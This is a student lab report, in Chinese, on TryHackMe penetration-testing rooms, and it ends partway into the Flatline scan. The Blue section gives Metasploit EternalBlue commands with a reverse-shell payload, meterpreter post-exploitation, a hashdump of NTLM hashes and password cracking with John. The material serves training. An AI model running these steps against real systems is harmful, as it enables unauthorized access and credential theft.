---
title: "滲透測試實務報告"
author: ["jj0908613073@gmail.com", "OSID: OS-61347103s"]
date: "2025-11-03"
subject: "Penetration Testing Lab Report"
keywords: [Penetration Testing, TryHackMe, Blue, Flatline, Badbyte, MS17-010, CVE]
subtitle: "TryHackMe 滲透測試實戰演練"
lang: "zh-TW"
titlepage: true
titlepage-color: "1E90FF"
titlepage-text-color: "FFFAFA"
titlepage-rule-color: "FFFAFA"
titlepage-rule-height: 2
book: true
classoption: oneside
code-block-font-size: \scriptsize
CJKmainfont: "Noto Sans CJK TC"
mainfont: "Noto Sans"
---

# 滲透測試實務報告

## 報告摘要

本報告記錄了針對三個 TryHackMe 實驗環境進行的滲透測試活動,包括:

1. **Blue 房間** - Windows 7 MS17-010 (EternalBlue) 漏洞利用
2. **Flatline 房間** - Windows Server 2019 FreeSWITCH 服務劫持
3. **Badbyte 房間** - Ubuntu Linux WordPress 插件漏洞利用與 SSH 端口轉發

測試時間: 2025年11月3日  
測試人員: 學生 (jj0908613073@gmail.com)  
實驗平台: TryHackMe (https://tryhackme.com)


## 測試環境

**攻擊機環境:**
- 作業系統: Kali Linux 
- IP 地址: 10.21.44.173
- 使用工具: Nmap, Metasploit Framework, 等

**目標系統:**
1. Blue 房間: 10.201.50.70 (Windows 7 Professional SP1)
2. Flatline 房間: 10.201.35.233 (Windows Server 2019 Build 10.0.17763)
3. Badbyte 房間: 10.201.93.19 (Ubuntu 20.04 LTS)

---

# 第一部分: Blue 房間滲透測試

## 1. 實驗背景

### 1.1 房間資訊
- **房間名稱**: Blue
- **難度**: Easy
- **類型**: Windows 漏洞利用
- **主要知識點**: MS17-010 (EternalBlue) 漏洞
- **參考資料**: 
  - TryHackMe Blue Room: https://tryhackme.com/room/blue
  - Microsoft MS17-010 公告: https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010

### 1.2 學習目標
- 理解 SMB 協議漏洞
- 掌握 Nmap 掃描技術
- 學習使用 Metasploit Framework
- 練習後滲透階段操作

---

## 2. 偵察階段 (Reconnaissance)

### 2.1 目標識別

**目標 IP 地址**: 10.201.50.70

首先,設定目標 IP 為環境變數以方便後續操作:

```bash
export TARGET_IP=10.201.50.70
```

### 2.2 端口掃描

使用 Nmap 進行全面的端口掃描和服務識別:

**執行命令:**
```bash
nmap -sV -sC $TARGET_IP
```

**參數說明:**
- `-sV`: 服務版本檢測 (Service Version Detection)
- `-sC`: 使用預設的 NSE 腳本進行掃描 (Default Scripts)
- `$TARGET_IP`: 目標 IP 地址

**參考資料:**
- Nmap 官方文檔: https://nmap.org/book/man.html
- Nmap 服務檢測: https://nmap.org/book/vscan.html

**掃描結果:**

```
root@ip-10-201-80-28:~# export TARGET_IP=10.201.50.70
root@ip-10-201-80-28:~# nmap -sV -sC $TARGET_IP

Starting Nmap 7.80 ( https://nmap.org ) at 2025-11-03 06:47 GMT
Nmap scan report for 10.201.50.70
Host is up (0.0011s latency).
Not shown: 991 closed ports

PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Professional 7601 Service Pack 1 microsoft-ds
3389/tcp  open  tcpwrapped
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49158/tcp open  msrpc        Microsoft Windows RPC
49159/tcp open  msrpc        Microsoft Windows RPC
MAC Address: 16:FF:C4:99:E7:E5 (Unknown)
Service Info: Host: JON-PC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 1h30m00s, deviation: 3h00m00s, median: 0s
|_nbstat: NetBIOS name: JON-PC, NetBIOS user: <unknown>, NetBIOS MAC: 16:ff:c4:99:e7:e5
| smb-os-discovery: 
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
|   OS CPE: cpe:/o:microsoft:windows_7::sp1:professional
|   Computer name: Jon-PC
|   NetBIOS computer name: JON-PC\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2025-11-03T00:48:03-06:00
| smb-security-mode: 
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   2.02: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2025-11-03T06:48:03
|_  start_date: 2025-11-03T06:26:42

Service detection performed.
Nmap done: 1 IP address (1 host up) scanned in 137.32 seconds
```

### 2.3 掃描結果分析

**關鍵發現:**

**問題 1: How many ports are open with a port number under 1000?**

端口號小於 1000 的開放端口有 **3 個**:

| 端口 | 服務 | 說明 |
|------|------|------|
| 135/tcp | MSRPC | Microsoft Windows RPC (遠程過程調用) |
| 139/tcp | NetBIOS-SSN | NetBIOS Session Service |
| 445/tcp | Microsoft-DS | SMB 服務 (Server Message Block) |

**答案: 3**

**系統資訊識別:**
- **作業系統**: Windows 7 Professional 7601 Service Pack 1
- **架構**: x64 (64-bit)
- **主機名**: JON-PC
- **工作群組**: WORKGROUP
- **NetBIOS 名稱**: JON-PC

**安全配置問題:**
- ⚠️ SMB 簽名已禁用 (message_signing: disabled) - 這是危險的預設配置
- ⚠️ 允許匿名 SMB 枚舉
- ⚠️ SMBv1 和 SMBv2 協議同時啟用

---

## 3. 漏洞掃描階段 (Vulnerability Assessment)

### 3.1 為什麼掃描 MS17-010 漏洞?

基於初始掃描結果,我決定針對 MS17-010 漏洞進行專項掃描,原因如下:

#### 理由 1: 作業系統版本特徵
目標運行 **Windows 7 Professional Service Pack 1**,這是 MS17-010 已知的受影響版本。Windows 7 已於 2020年1月14日停止支援,不再接收安全更新。

#### 理由 2: SMB 服務暴露
掃描發現 **445/tcp 端口開放**,這是 SMB 協議的標準端口,也是 MS17-010 漏洞的攻擊向量。

#### 理由 3: 漏洞的嚴重性
MS17-010 (EternalBlue) 是網路安全史上最嚴重的漏洞之一:
- **CVSS 評分**: 9.3 (極高危)
- **攻擊類型**: 遠程代碼執行 (RCE)
- **認證需求**: 無需認證
- **真實威脅**: 被 WannaCry 和 NotPetya 勒索軟體利用

**參考資料:**
- CVE-2017-0143: https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
- WannaCry 分析: https://www.us-cert.gov/ncas/alerts/TA17-132A

#### 理由 4: 滲透測試標準流程
當在 Windows 系統上發現 SMB 服務時,檢查 MS17-010 是標準的滲透測試程序:
1. 服務識別 → 發現 SMB (445/tcp)
2. 版本確認 → Windows 7 SP1
3. 漏洞研究 → 該版本的已知高危漏洞
4. 針對性掃描 → 使用專門的漏洞檢測腳本

#### 理由 5: 高成功率
MS17-010 具有以下特點,使其成為滲透測試的首選目標:
- 公開且可靠的利用工具 (Metasploit)
- 無需有效憑證即可利用
- 成功後直接獲得 SYSTEM 權限
- 利用過程記錄完整,便於學習

### 3.2 執行漏洞掃描

使用 Nmap 的 NSE (Nmap Scripting Engine) 腳本進行漏洞驗證:

**執行命令:**
```bash
nmap -p445 --script smb-vuln-ms17-010 $TARGET_IP
```

**參數說明:**
- `-p445`: 僅掃描 445 端口 (SMB)
- `--script smb-vuln-ms17-010`: 使用 MS17-010 漏洞檢測腳本

**參考資料:**
- Nmap NSE 腳本文檔: https://nmap.org/nsedoc/scripts/smb-vuln-ms17-010.html

**掃描結果:**

```
root@ip-10-201-80-28:~# nmap -p445 --script smb-vuln-ms17-010 $TARGET_IP

Starting Nmap 7.80 ( https://nmap.org ) at 2025-11-03 06:54 GMT
Nmap scan report for 10.201.50.70
Host is up (0.00012s latency).

PORT    STATE SERVICE
445/tcp open  microsoft-ds
MAC Address: 16:FF:C4:99:E7:E5 (Unknown)

Host script results:
| smb-vuln-ms17-010: 
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|           
|     Disclosure date: 2017-03-14
|     References:
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|       https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143

Nmap done: 1 IP address (1 host up) scanned in 0.48 seconds
```

### 3.3 漏洞確認

**問題 2: What is this machine vulnerable to? (Answer in the form of: ms??-???, ex: ms08-067)**

掃描結果確認目標系統存在 **MS17-010** 漏洞。

**答案: ms17-010**

**漏洞詳細資訊:**
- **狀態**: VULNERABLE (易受攻擊)
- **CVE 編號**: CVE-2017-0143
- **風險等級**: HIGH (高危)
- **漏洞類型**: 遠程代碼執行 (Remote Code Execution)
- **披露日期**: 2017年3月14日

---

## 4. 漏洞利用階段 (Exploitation)

### 4.1 MS17-010 (EternalBlue) 漏洞說明

**技術原理:**

MS17-010 是 Microsoft SMBv1 協議中的一個嚴重漏洞。該漏洞存在於 srv.sys 核心驅動程式中,當處理特製的 SMB 封包時,會發生緩衝區溢出。

**攻擊流程:**
1. 攻擊者向目標的 445 端口發送特製的 SMB 封包
2. SMBv1 處理封包時發生緩衝區溢出
3. 攻擊者利用溢出執行任意代碼
4. 代碼在核心模式 (Ring 0) 執行
5. 獲得 NT AUTHORITY\SYSTEM 權限

**參考資料:**
- Microsoft 安全公告: https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010
- EternalBlue 技術分析: https://research.checkpoint.com/2017/eternalblue-everything-know/

### 4.2 使用 Metasploit Framework 進行利用

#### 4.2.1 啟動 Metasploit

```bash
msfconsole
```

**參考資料:**
- Metasploit 官方文檔: https://docs.metasploit.com/
- Metasploit Unleashed 教學: https://www.offensive-security.com/metasploit-unleashed/

#### 4.2.2 搜尋可用的 Exploit 模組

```bash
search ms17-010
```

**搜尋結果:**

```
msf6 > search ms17-010

Matching Modules
================

   #   Name                                           Disclosure Date  Rank     Check  Description
   -   ----                                           ---------------  ----     -----  -----------
   0   exploit/windows/smb/ms17_010_eternalblue       2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   10  exploit/windows/smb/ms17_010_psexec            2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
   19  auxiliary/admin/smb/ms17_010_command           2017-03-14       normal   No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution
   24  auxiliary/scanner/smb/smb_ms17_010             .                normal   No     MS17-010 SMB RCE Detection
   27  exploit/windows/smb/smb_doublepulsar_rce       2017-04-14       great    Yes    SMB DOUBLEPULSAR Remote Code Execution
```

我們選擇使用 **exploit/windows/smb/ms17_010_eternalblue** 模組。

#### 4.2.3 配置 Exploit 模組

```bash
# 使用 EternalBlue 模組
use exploit/windows/smb/ms17_010_eternalblue

# 設定目標主機
set RHOSTS 10.201.50.70

# 設定攻擊機 IP
set LHOST 10.21.44.173

# 設定 Payload (使用 shell 而非 meterpreter)
set PAYLOAD windows/x64/shell/reverse_tcp

# 查看設定
show options
```

**配置結果:**

```
msf6 exploit(windows/smb/ms17_010_eternalblue) > show options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS         10.201.50.70     yes       The target host(s)
   RPORT          445              yes       The target port (TCP)
   SMBDomain                       no        (Optional) The Windows domain to use for authentication
   SMBPass                         no        (Optional) The password for the specified username
   SMBUser                         no        (Optional) The username to authenticate as
   VERIFY_ARCH    true             yes       Check if remote architecture matches exploit Target
   VERIFY_TARGET  true             yes       Check if remote OS matches exploit Target

Payload options (windows/x64/shell/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique
   LHOST     10.21.44.173     yes       The listen address
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Automatic Target
```

#### 4.2.4 執行 Exploit

```bash
run
# 或
exploit
```

**執行結果:**

```
msf6 exploit(windows/smb/ms17_010_eternalblue) > run

[*] Started reverse TCP handler on 10.201.80.28:4444 
[*] 10.201.50.70:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.201.50.70:445      - Host is likely VULNERABLE to MS17-010! - Windows 7 Professional 7601 Service Pack 1 x64 (64-bit)
[*] 10.201.50.70:445      - Scanned 1 of 1 hosts (100% complete)
[+] 10.201.50.70:445 - The target is vulnerable.
[*] 10.201.50.70:445 - Connecting to target for exploitation.
[+] 10.201.50.70:445 - Connection established for exploitation.
[+] 10.201.50.70:445 - Target OS selected valid for OS indicated by SMB reply
[*] 10.201.50.70:445 - CORE raw buffer dump (42 bytes)
[*] 10.201.50.70:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 50 72 6f 66 65 73  Windows 7 Profes
[*] 10.201.50.70:445 - 0x00000010  73 69 6f 6e 61 6c 20 37 36 30 31 20 53 65 72 76  sional 7601 Serv
[*] 10.201.50.70:445 - 0x00000020  69 63 65 20 50 61 63 6b 20 31                    ice Pack 1      
[+] 10.201.50.70:445 - Target arch selected valid for arch indicated by DCE/RPC reply
[*] 10.201.50.70:445 - Trying exploit with 12 Groom Allocations.
[*] 10.201.50.70:445 - Sending all but last fragment of exploit packet
[*] 10.201.50.70:445 - Starting non-paged pool grooming
[+] 10.201.50.70:445 - Sending SMBv2 buffers
[+] 10.201.50.70:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 10.201.50.70:445 - Sending final SMBv2 buffers.
[*] 10.201.50.70:445 - Sending last fragment of exploit packet!
[*] 10.201.50.70:445 - Receiving response from exploit packet
[+] 10.201.50.70:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 10.201.50.70:445 - Sending egg to corrupted connection.
[*] 10.201.50.70:445 - Triggering free of corrupted buffer.
[*] Sending stage (336 bytes) to 10.201.50.70
[*] Command shell session 1 opened (10.21.44.173:4444 -> 10.201.50.70:49178) at 2025-11-03 07:16:26 +0000
[+] 10.201.50.70:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.201.50.70:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.201.50.70:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=

Shell Banner:
Microsoft Windows [Version 6.1.7601]
-----
```

**成功標誌:**
- ✅ `[+] ETERNALBLUE overwrite completed successfully` - 漏洞利用成功
- ✅ `[*] Command shell session 1 opened` - Shell 連接已建立
- ✅ `[+] WIN` - 成功取得系統存取權限

---

## 5. 後滲透階段 (Post-Exploitation)

### 5.1 驗證系統權限

獲得 shell 後,首先驗證當前權限:

```cmd
whoami
```

**輸出結果:**
```
C:\Windows\system32> whoami
whoami
nt authority\system
```

**權限分析:**
- 獲得了 **NT AUTHORITY\SYSTEM** 權限
- 這是 Windows 系統的最高權限級別
- 等同於 Linux/Unix 系統的 root 權限
- 具有完全的系統控制權

### 5.2 Shell 轉換為 Meterpreter

為了使用更強大的後滲透功能,我們嘗試將普通 shell 轉換為 Meterpreter。

**步驟:**

1. 按 `Ctrl + Z` 將 shell 放到背景:
```
C:\Windows\system32> ^Z
Background session 1? [y/N]  y
```

2. 查看當前 sessions:
```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > sessions

Active sessions
===============

  Id  Name  Type               Information                        Connection
  --  ----  ----               -----------                        ----------
  1         shell x64/windows  Shell Banner: Microsoft Windows [  10.21.44.173:4444 -> 10.201.50.70:49178
                               Version 6.1.7601] -----            
```

3. 使用 shell_to_meterpreter 模組:

**問題: What is the name of the post module we will use to convert shell to meterpreter?**

**答案: post/multi/manage/shell_to_meterpreter**

```bash
use post/multi/manage/shell_to_meterpreter
set SESSION 1
set LHOST 10.21.44.173
show options
run
```

**參考資料:**
- Shell to Meterpreter 模組: https://www.rapid7.com/db/modules/post/multi/manage/shell_to_meterpreter/

**執行結果:**
```
msf6 post(multi/manage/shell_to_meterpreter) > run

[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 10.201.80.28:4433 
[*] Post module execution completed
```

**說明:**  
Shell 到 Meterpreter 的轉換已啟動。此過程會在目標系統上注入 Meterpreter payload,建立更功能強大的連接。

### 5.3 系統資訊收集

使用獲得的 shell 存取權限收集系統資訊:

```cmd
# 查看系統資訊
systeminfo
```

**預期輸出:**
```
:\Windows\system32>systeminfo
systeminfo

Host Name:                 JON-PC
OS Name:                   Microsoft Windows 7 Professional 
OS Version:                6.1.7601 Service Pack 1 Build 7601
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Workstation
OS Build Type:             Multiprocessor Free
Registered Owner:          Jon
Registered Organization:   
Product ID:                00371-177-0000061-85337
Original Install Date:     12/12/2018, 9:13:23 PM
System Boot Time:          11/3/2025, 12:25:52 AM
System Manufacturer:       Xen
System Model:              HVM domU
System Type:               x64-based PC
Processor(s):              1 Processor(s) Installed.
                           [01]: Intel64 Family 6 Model 79 Stepping 1 GenuineIntel ~2300 Mhz
BIOS Version:              Xen 4.11.amazon, 8/24/2006
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (UTC-06:00) Central Time (US & Canada)
Total Physical Memory:     2,048 MB
Available Physical Memory: 1,451 MB
Virtual Memory: Max Size:  4,095 MB
Virtual Memory: Available: 3,297 MB
Virtual Memory: In Use:    798 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 2 Hotfix(s) Installed.
                           [01]: KB2534111
                           [02]: KB976902
Network Card(s):           1 NIC(s) Installed.
                           [01]: AWS PV Network Device
                                 Connection Name: Local Area Connection 2
                                 DHCP Enabled:    Yes
                                 DHCP Server:     10.201.0.1
                                 IP address(es)
                                 [01]: 10.201.50.70
                                 [02]: fe80::45db:99b1:fe6e:de15

```
```cmd
sessions -l
sessions -i 2 
ps
migrate 416
```
**預期輸出:**
```
Process List
============

 PID   PPID  Name        Arch  Session  User              Path
 ---   ----  ----        ----  -------  ----              ----
 0     0     [System Pr
             ocess]
 4     0     System      x64   0
 416   4     smss.exe    x64   0        NT AUTHORITY\SYS  \SystemRoot\Syste
                                        TEM               m32\smss.exe
 544   536   csrss.exe   x64   0        NT AUTHORITY\SYS  C:\Windows\system
                                        TEM               32\csrss.exe
 588   692   svchost.ex  x64   0        NT AUTHORITY\SYS
             e                          TEM
 592   536   wininit.ex  x64   0        NT AUTHORITY\SYS  C:\Windows\system
             e                          TEM               32\wininit.exe
 604   584   csrss.exe   x64   1        NT AUTHORITY\SYS  C:\Windows\system
                                        TEM               32\csrss.exe
 644   584   winlogon.e  x64   1        NT AUTHORITY\SYS  C:\Windows\system
             xe                         TEM               32\winlogon.exe
 692   592   services.e  x64   0        NT AUTHORITY\SYS  C:\Windows\system
             xe                         TEM               32\services.exe
 700   592   lsass.exe   x64   0        NT AUTHORITY\SYS  C:\Windows\system
                                        TEM               32\lsass.exe
 708   592   lsm.exe     x64   0        NT AUTHORITY\SYS  C:\Windows\system
                                        TEM               32\lsm.exe
 816   692   svchost.ex  x64   0        NT AUTHORITY\SYS
             e                          TEM
 856   544   conhost.ex  x64   0        NT AUTHORITY\SYS  C:\Windows\system
             e                          TEM               32\conhost.exe
 884   692   svchost.ex  x64   0        NT AUTHORITY\NET
             e                          WORK SERVICE
 932   692   svchost.ex  x64   0        NT AUTHORITY\LOC
             e                          AL SERVICE
 1000  644   LogonUI.ex  x64   1        NT AUTHORITY\SYS  C:\Windows\system
             e                          TEM               32\LogonUI.exe
 1020  692   svchost.ex  x64   0        NT AUTHORITY\SYS
             e                          TEM
 1060  692   svchost.ex  x64   0        NT AUTHORITY\LOC
             e                          AL SERVICE
 1160  692   svchost.ex  x64   0        NT AUTHORITY\NET
             e                          WORK SERVICE
 1320  692   svchost.ex  x64   0        NT AUTHORITY\LOC
             e                          AL SERVICE
 1388  692   amazon-ssm  x64   0        NT AUTHORITY\SYS  C:\Program Files\
             -agent.exe                 TEM               Amazon\SSM\amazon
                                                          -ssm-agent.exe
 1404  692   svchost.ex  x64   0        NT AUTHORITY\SYS
             e                          TEM
 1460  692   LiteAgent.  x64   0        NT AUTHORITY\SYS  C:\Program Files\
             exe                        TEM               Amazon\XenTools\L
                                                          iteAgent.exe
 1596  692   Ec2Config.  x64   0        NT AUTHORITY\SYS  C:\Program Files\
             exe                        TEM               Amazon\Ec2ConfigS
                                                          ervice\Ec2Config.
                                                          exe
 1924  692   svchost.ex  x64   0        NT AUTHORITY\NET
             e                          WORK SERVICE
 2236  1284  cmd.exe     x64   0        NT AUTHORITY\SYS  C:\Windows\System
                                        TEM               32\cmd.exe
 2332  1596  powershell  x64   0        NT AUTHORITY\SYS  C:\Windows\system
             .exe                       TEM               32\WindowsPowerSh
                                                          ell\v1.0\powershe
                                                          ll.exe
 2344  544   conhost.ex  x64   0        NT AUTHORITY\SYS  C:\Windows\system
             e                          TEM               32\conhost.exe
 2428  692   spoolsv.ex  x64   0        NT AUTHORITY\SYS
             e                          TEM
 2448  816   WmiPrvSE.e
             xe
 2500  692   SearchInde  x64   0        NT AUTHORITY\SYS
             xer.exe                    TEM
 2548  692   TrustedIns  x64   0        NT AUTHORITY\SYS
             taller.exe                 TEM
 2696  544   conhost.ex  x64   0        NT AUTHORITY\SYS  C:\Windows\system
             e                          TEM               32\conhost.exe
 2816  692   sppsvc.exe  x64   0        NT AUTHORITY\NET
                                        WORK SERVICE
 2840  1312  powershell  x64   0        NT AUTHORITY\SYS  C:\Windows\System
             .exe                       TEM               32\WindowsPowerSh
                                                          ell\v1.0\powershe
                                                          ll.exe
 2848  692   svchost.ex  x64   0        NT AUTHORITY\LOC
             e                          AL SERVICE
 2896  692   vds.exe     x64   0        NT AUTHORITY\SYS
                                        TEM
```
[*] Migrating from 2840 to 416...

### 5.4 Dump the non-default user's password and crack it!
Task 4: Cracking  任務 4：破解
#### 破解密碼
```cmd

meterpreter > hashdump

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Jon:1000:aad3b435b51404eeaad3b435b51404ee:ffb43f0de35be4d9917ac0cc8ad57f8d:::
```
──(kali㉿kali)-[~]
└─$ vim hash.txt

另外開一個terminal 貼上上面那一串
```cmd

john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

```
```
Created directory: /home/kali/.john
Using default input encoding: UTF-8
Loaded 2 password hashes with no different salts (NT [MD4 128/128 SSE2 4x3])
Warning: no OpenMP support for this hash type, consider --fork=2
Press 'q' or Ctrl-C to abort, almost any other key for status
                 (Administrator)     
alqfna22         (Jon)     
2g 0:00:00:00 DONE (2025-11-03 05:43) 2.666g/s 13600Kp/s 13600Kc/s 13606KC/s alqui..alpusidi
Warning: passwords printed above might not be all those cracked
Use the "--show --format=NT" options to display all of the cracked passwords reliably
Session completed. 

```
### Task 5 Find flags!
#### Flag1? This flag can be found at the system root. 
```cmd
meterpreter > cd C:\\
meterpreter > dir
```
```
Listing: C:\
============

Mode           Size   Type  Last modified           Name
----           ----   ----  -------------           ----
040777/rwxrwx  0      dir   2018-12-12 22:13:36 -0  $Recycle.Bin
rwx                         500
040777/rwxrwx  0      dir   2009-07-14 01:08:56 -0  Documents and Settings
rwx                         400
040777/rwxrwx  0      dir   2009-07-13 23:20:08 -0  PerfLogs
rwx                         400
040555/r-xr-x  4096   dir   2019-03-17 18:22:01 -0  Program Files
r-x                         400
040555/r-xr-x  4096   dir   2019-03-17 18:28:38 -0  Program Files (x86)
r-x                         400
040777/rwxrwx  4096   dir   2019-03-17 18:35:57 -0  ProgramData
rwx                         400
040777/rwxrwx  0      dir   2018-12-12 22:13:22 -0  Recovery
rwx                         500
040777/rwxrwx  4096   dir   2025-11-03 02:15:15 -0  System Volume Informati
rwx                         500                     on
040555/r-xr-x  4096   dir   2018-12-12 22:13:28 -0  Users
r-x                         500
040777/rwxrwx  16384  dir   2025-11-03 05:16:06 -0  Windows
rwx                         500
040777/rwxrwx  0      dir   2025-11-03 01:27:16 -0  badr
rwx                         500
100666/rw-rw-  24     fil   2019-03-17 15:27:21 -0  flag1.txt
rw-                         400
000000/------  0      fif   1969-12-31 19:00:00 -0  hiberfil.sys
---                         500
000000/------  0      fif   1969-12-31 19:00:00 -0  pagefile.sys
---                         500
```
``` cmd
cat flag1.txt
```
```
flag{access_the_machine}
```
![alt text](image-6.png)
![alt text](image.png)
#### Flag 2 
```cmd
search -f flag2.txt

```
Found 1 result...
=================

Path                                  Size (bytes)  Modified (UTC)
----                                  ------------  --------------
c:\Windows\System32\config\flag2.txt  34            2019-03-17 15:32:48 -0400
```cmd
meterpreter > cat C:\\Windows\\System32\\config\\flag2.txt
```
flag{sam_database_elevated_access} 
![alt text](image-2.png)
#### flag3? This flag can be found in an excellent location to loot. After all, Administrators usually have pretty interesting things saved. 
```cmd
cd Users\\
ls
cd Jon\\
cd Documents\\

```
Listing: C:\Users
=================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
040777/rwxrwxrwx  0     dir   2009-07-14 01:08:56 -0400  All Users
040555/r-xr-xr-x  8192  dir   2009-07-14 03:07:31 -0400  Default
040777/rwxrwxrwx  0     dir   2009-07-14 01:08:56 -0400  Default User
040777/rwxrwxrwx  8192  dir   2018-12-12 22:13:45 -0500  Jon
040555/r-xr-xr-x  4096  dir   2011-04-12 04:28:15 -0400  Public
100666/rw-rw-rw-  174   fil   2009-07-14 00:54:24 -0400  desktop.ini
```cmd
ls
```
Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
040777/rwxrwxrwx  0     dir   2018-12-12 22:13:31 -0500  My Music
040777/rwxrwxrwx  0     dir   2018-12-12 22:13:31 -0500  My Pictures
040777/rwxrwxrwx  0     dir   2018-12-12 22:13:31 -0500  My Videos
100666/rw-rw-rw-  402   fil   2018-12-12 22:13:48 -0500  desktop.ini
100666/rw-rw-rw-  37    fil   2019-03-17 15:26:36 -0400  flag3.txt
```cmd
cat flag3.txt
```
flag{admin_documents_can_be_valuable}
![alt text](image-3.png)
**說明:**  
由於我們擁有 SYSTEM 權限,可以存取系統上的任何檔案,包括管理員的私有目錄。
參考資料:https://www.youtube.com/watch?v=32W6Y8fVFzg
https://medium.com/@ogungbadeenitan/tryhackme-room-blue-walkthrough-f2fb3d7b3e80
---

## 6. Blue 房間總結
![alt text](image-1.png)
### 6.1 攻擊鏈總結

```
偵察 → 端口掃描 → 漏洞識別 → 漏洞利用 → 權限提升 → 資料收集
  ↓         ↓          ↓           ↓          ↓          ↓
Nmap    發現SMB    MS17-010   Metasploit  SYSTEM權限   Flags
```

### 6.2 關鍵發現

| 項目 | 發現 | 風險等級 |
|------|------|----------|
| 作業系統 | Windows 7 SP1 (已停止支援) | 高 |
| 漏洞 | MS17-010 (EternalBlue) | 極高 |
| SMB 配置 | 簽名已禁用 | 中 |
| 權限獲得 | NT AUTHORITY\SYSTEM | - |

### 6.4 學習要點

1. **Nmap 掃描技巧**: 使用 `-sV` 和 `-sC` 參數進行全面掃描
2. **漏洞研究**: 針對特定服務搜尋已知漏洞
3. **Metasploit 使用**: 從搜尋、配置到執行的完整流程
4. **權限驗證**: 利用成功後務必確認獲得的權限級別
5. **後滲透操作**: 系統枚舉和資料收集的重要性

---

# 第二部分: Flatline 房間滲透測試

## 1. 實驗背景

### 1.1 房間資訊
- **房間名稱**: Flatline
  - TryHackMe Flatline Room: https://tryhackme.com/room/flatline

---
#### 步驟 1: 設定目標並開始掃描
```
┌──(kali㉿kali)-[~]
└─$ export TARGET_IP_FLATLINE=10.201.35.233

                                                                           
┌──(kali㉿kali)-[~]
└─$ nmap -Pn -sV -sC $TARGET_IP_FLATLINE
```
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-04 01:05 EST
Stats: 0:00:43 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 100.00% done; ETC: 01:05 (0:00:00 remaining)
Stats: 0:00:47 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 98.26% done; ETC: 01:05 (0:00:00 remaining)
Stats: 0:00:49 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 68.75% done; ETC: 01:05 (0:00:00 remaining)
Stats: 0:00:50 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 87.50% done; ETC: 01:05 (0:00:00 remaining)
Nmap scan report for 10.201.35.233
Host is up (0.41s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT     STATE SERVICE          VERSION
3389/tcp open  ms-wbt-server    Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: WIN-EOM4PK0578N
|   NetBIOS_Domain_Name: WIN-EOM4PK0578N
|   NetBIOS_Computer_Name: WIN-EOM4PK0578N
|   DNS_Domain_Name: WIN-EOM4PK0578N
|   DNS_Computer_Name: WIN-EOM4PK0578N
|   Product_Version: 10.0.17763
|_  System_Time: 2025-11-04T06:05:46+00:00
|_ssl-date: 2025-11-04T06:05:49+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=WIN-EOM4PK0578N
| Not valid before: 2025-11-03T05:52:08
|_Not valid after:  2026-05-05T05:52:08
